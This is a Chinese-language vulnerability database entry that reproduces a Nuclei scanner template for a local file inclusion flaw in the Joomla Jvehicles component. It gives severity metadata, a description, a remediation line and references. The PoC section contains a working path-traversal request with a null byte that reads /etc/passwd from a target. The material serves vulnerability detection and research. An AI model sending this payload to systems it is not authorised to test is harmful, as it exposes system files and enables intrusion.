---
title: 'joomla-jvehicles-lfi: Joomla! Component com_sef - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla Jvehicles LFI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-jvehicles-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ALbj1pUVHTA2l_vl4tomOBDS9vQkIRRwbtL1m5FGvFiUbU5UWdeLu-On_V-8Z5Pk5juyAouiUNegM8b3tFxsiHoJPn_QtWbueP_IB0oguEAfgFYDrujFfMWwCQ
references:
- https://www.exploit-db.com/exploits/14213
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-jvehicles-lfi.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_jvehicles_lfi/
- https://github.com/xinZa1/template/blob/main/joomla-jvehicles-lfi.yaml
- https://www.exploit-db.com/exploits/12084
---

# joomla-jvehicles-lfi: Joomla! Component com_sef - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ALbj1pUVHTA2l_vl4tomOBDS9vQkIRRwbtL1m5FGvFiUbU5UWdeLu-On_V-8Z5Pk5juyAouiUNegM8b3tFxsiHoJPn_QtWbueP_IB0oguEAfgFYDrujFfMWwCQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla Jvehicles LFI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A local file inclusion vulnerability in the Jvehicles (com_jvehicles) component version 1.0 for Joomla! allows remote attackers to load arbitrary files via the controller parameter in index.php.

## PoC

```yaml
id: joomla-jvehicles-lfi

info:
  name: Joomla! Component com_sef - Local File Inclusion
  author: daffainfo
  severity: high
  description: A local file inclusion vulnerability in the Jvehicles (com_jvehicles) component version 1.0 for Joomla! allows remote attackers to load arbitrary files via the controller parameter in index.php.
  remediation: Upgrade to the latest version to mitigate this vulnerability.
  reference:
    - https://www.exploit-db.com/exploits/11997
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: joomla,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?option=com_jvehicles&controller=../../../../../../../../../../etc/passwd%00"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e03ca26e4feb782392a74596f4e88f1b1df660d32847865bd5d0dbab8483a47a022100c29b633a3cb88e76f30310c5553bdb43498ce24d01600cdabb813b62ca6408c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-jvehicles-lfi-joomla-component-com-sef-local-file-inclusion.yaml`](../../pocs/2025/2025_joomla-jvehicles-lfi-joomla-component-com-sef-local-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/14213
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-jvehicles-lfi.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_jvehicles_lfi/
- https://github.com/xinZa1/template/blob/main/joomla-jvehicles-lfi.yaml
- https://www.exploit-db.com/exploits/12084
